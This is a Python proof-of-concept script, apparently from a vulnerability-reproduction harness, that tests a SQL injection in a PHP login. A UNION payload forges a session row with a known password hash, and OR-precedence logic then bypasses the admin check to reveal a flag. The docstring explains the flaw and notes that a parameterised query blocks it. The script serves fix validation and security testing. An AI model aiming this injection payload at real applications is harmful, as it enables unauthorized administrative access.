"""Variant (class: SQL injection, CWE-89) - UNION forged session, OR-logic admin bypass.

Same technique as variant_1 (a UNION forges a logged-in session with the public ``student`` hash),
but the forged ``ID`` uses boolean ``OR`` logic instead of a comment: ``admin.php`` runs
``SELECT ID FROM credential WHERE ID='1' OR ID='1' AND isAdmin=1``; operator precedence makes the
bare ``ID='1'`` term (the real student row) satisfy the query on its own, so a row is returned and
the flag is printed without needing any ``isAdmin=1`` account to exist. Like variant_1 it is a
single statement, so it also defeats the stacking-only bad fix; a parameterised ``admin.php`` (the
reference fix, binding ``$userID`` as an integer) blocks it.

Contract: as ``poc_target.py``.
"""
import http.cookiejar
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

STUDENT_HASH = "$2y$10$WaAQGaF/GmaHPxrr6Pjvm.2qmKKoUAeaKR2iWeieBezaGYizI9eKC"

# Forged row: ID = "1' OR ID='1" (precedence makes ID='1' alone satisfy admin.php's query).
INJECT = ("zzz' UNION SELECT '1'' OR ID=''1', 'zzz', '" + STUDENT_HASH + "'-- -")


def session():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def call(opener, path, data=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    resp = opener.open(urllib.request.Request(base + path, data=body), timeout=25)  # noqa: S310
    return resp.read().decode("utf-8", "replace")


try:
    op = session()
    call(op, "/login.php", {"username": INJECT, "password": "student"})
    body = call(op, "/admin.php")
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
